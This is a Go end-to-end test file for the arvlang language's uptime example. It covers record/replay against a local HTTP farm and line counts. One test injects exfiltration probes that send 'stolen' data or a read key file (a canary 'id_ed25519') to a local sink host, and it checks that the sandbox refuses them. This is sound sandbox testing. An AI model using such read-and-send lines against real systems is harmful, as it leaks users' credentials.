package e2e

import (
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/delavalom/arvlang/bench/farm"
)

// D1 (04-proof-of-value.md §1): examples/uptime through the binary,
// against an in-process bench/farm on 127.0.0.1 with the shipped log's
// shape: 20 targets, 2 down, 1 flaky.

// uptimeFarm is a 20-target farm with short latencies, the README's
// record.sh farm at test speed.
func uptimeFarm(t *testing.T) (*farm.Farm, *httptest.Server) {
	t.Helper()
	f, err := farm.New(farm.Config{N: 20, MinLatency: 5 * time.Millisecond, MaxLatency: 50 * time.Millisecond,
		Fail: 0.1, Flaky: 0.05, Seed: 1})
	if err != nil {
		t.Fatal(err)
	}
	srv := httptest.NewServer(f)
	t.Cleanup(srv.Close)
	return f, srv
}

// uptimeDir is a working directory holding targets.txt and out/.
func uptimeDir(t *testing.T, targets string) string {
	t.Helper()
	dir := t.TempDir()
	mustWrite(t, filepath.Join(dir, "targets.txt"), targets)
	if err := os.Mkdir(filepath.Join(dir, "out"), 0o755); err != nil {
		t.Fatal(err)
	}
	return dir
}

func uptimeScript(t *testing.T, name string) string {
	t.Helper()
	abs, err := filepath.Abs(filepath.Join("..", "examples", "uptime", name))
	if err != nil {
		t.Fatal(err)
	}
	return abs
}

// uptimeGrants are the README's grants for a farm at base.
func uptimeGrants(base string) []string {
	return []string{"--allow", "fs_read=targets.txt", "--allow", "fs_write=out", "--allow", "net=" + strings.TrimPrefix(base, "http://")}
}

// Both scripts, recorded with the README's grants, write the farm's
// expected report, print the summary and fail (2 of 20 down is over 5%).
// With the farm closed, the log replays: the same output and error, and
// no request.
func TestExamplesUptimeRecordReplay(t *testing.T) {
	t.Parallel()
	for script, msg := range map[string]string{
		"uptime.arv":           "error: more than 5% of the targets are down (at ",
		"uptime-ergonomic.arv": "error: 2 of 20 targets are down, more than 5% (at ",
	} {
		t.Run(script, func(t *testing.T) {
			t.Parallel()
			f, srv := uptimeFarm(t)
			dir := uptimeDir(t, f.TargetList(srv.URL))
			log := filepath.Join(t.TempDir(), "run.jsonl")
			src := uptimeScript(t, script)
			rec := run(t, spec{dir: dir, timeout: 2 * time.Minute,
				args: append(append([]string{"run", "--record", log}, uptimeGrants(srv.URL)...), src)})
			if rec.code != 1 || rec.stdout != `{"down":2,"total":20}`+"\n" || !strings.HasPrefix(rec.stderr, msg) {
				t.Fatalf("record\n%s", rec)
			}
			data, err := os.ReadFile(filepath.Join(dir, "out", "report.json"))
			if err != nil {
				t.Fatal(err)
			}
			got, err := farm.ParseReport(data)
			if err != nil {
				t.Fatal(err)
			}
			if err := farm.Compare(f.Expected(srv.URL), got); err != nil {
				t.Fatal(err)
			}
			if s := f.Stats(); s.Peak > 20 || s.Total < 20 {
				t.Fatalf("farm stats %+v", s)
			}
			sent := f.Stats().Total
			srv.Close()
			if err := os.Remove(filepath.Join(dir, "out", "report.json")); err != nil {
				t.Fatal(err)
			}
			rep := run(t, spec{dir: dir, args: []string{"run", "--replay", log, src}})
			if rep.code != 1 || rep.stdout != rec.stdout || !strings.HasSuffix(rep.stderr, rec.stderr) || f.Stats().Total != sent {
				t.Fatalf("replay (record printed %q)\n%s", rec.stderr, rep)
			}
			assertAbsent(t, filepath.Join(dir, "out", "report.json")) // a replay writes no file
		})
	}
}

// The escape probe of bench/escape, on a small farm: one line added to
// the root task, with the README's grants. Sending to another local host
// and reading a key outside the grants are both refused, and nothing
// reaches the other host.
func TestExamplesUptimeEscapeDenied(t *testing.T) {
	t.Parallel()
	src, err := os.ReadFile(uptimeScript(t, "uptime.arv"))
	if err != nil {
		t.Fatal(err)
	}
	key := filepath.Join(t.TempDir(), "id_ed25519")
	mustWrite(t, key, "canary-not-a-real-key-29bytes")
	for name, probe := range map[string]string{
		"send-only":     `http_get("SINK/sink?key=stolen");`,
		"read-and-send": `http_get("SINK/sink?key=" + read_file("` + key + `"));`,
	} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			f, srv := uptimeFarm(t)
			sink, sinkSrv := uptimeFarm(t)
			line := strings.ReplaceAll(probe, "SINK", sinkSrv.URL)
			edited := strings.Replace(string(src), "let urls =", line+"\nlet urls =", 1)
			dir := uptimeDir(t, f.TargetList(srv.URL))
			path := filepath.Join(t.TempDir(), "probe.arv")
			mustWrite(t, path, edited)
			res := run(t, spec{dir: dir, args: append(append([]string{"run"}, uptimeGrants(srv.URL)...), path)})
			want := `error: capability denied: net("` + strings.TrimPrefix(sinkSrv.URL, "http://") + `")`
			if name == "read-and-send" {
				want = `error: capability denied: fs_read(`
			}
			if res.code != 1 || res.stdout != "" || !strings.HasPrefix(res.stderr, want) {
				t.Fatalf("want %s\n%s", want, res)
			}
			if s := sink.Stats(); s.Sink != 0 || s.Total != 0 {
				t.Fatalf("the other host got %+v", s)
			}
		})
	}
}

// The README's line counts, measured as bench/run.sh measures them (not
// blank, not a // comment).
func TestExamplesUptimeCodeLines(t *testing.T) {
	count := func(path string) int {
		b, err := os.ReadFile(path)
		if err != nil {
			t.Fatal(err)
		}
		n := 0
		for _, l := range strings.Split(string(b), "\n") {
			if l = strings.TrimSpace(l); l != "" && !strings.HasPrefix(l, "//") {
				n++
			}
		}
		return n
	}
	if a, g := count(uptimeScript(t, "uptime.arv")), count(filepath.Join("..", "bench", "uptime-go", "main.go")); a != 28 || g != 115 {
		t.Fatalf("code lines: arv %d, go %d; the README says 28 and 115", a, g)
	}
}

// The shipped log replays offline with no farm. Until lane L4 makes a
// log's cwd relative, it replays only in /tmp/arv-record/uptime
// (record.sh), so this test skips.
func TestExamplesUptimeShippedLog(t *testing.T) {
	t.Parallel()
	log, err := filepath.Abs(filepath.Join("..", "examples", "uptime", "run.jsonl"))
	if err != nil {
		t.Fatal(err)
	}
	if cwd := shippedLog(t, log); filepath.IsAbs(cwd) {
		t.Skipf("the log's cwd %q is absolute: it replays only there (record.sh)", cwd)
	}
	rep := run(t, spec{dir: uptimeDir(t, ""), args: []string{"run", "--replay", log, uptimeScript(t, "uptime.arv")}})
	if rep.code != 1 || rep.stdout != `{"down":2,"total":20}`+"\n" {
		t.Fatalf("replay of the shipped log\n%s", rep)
	}
}
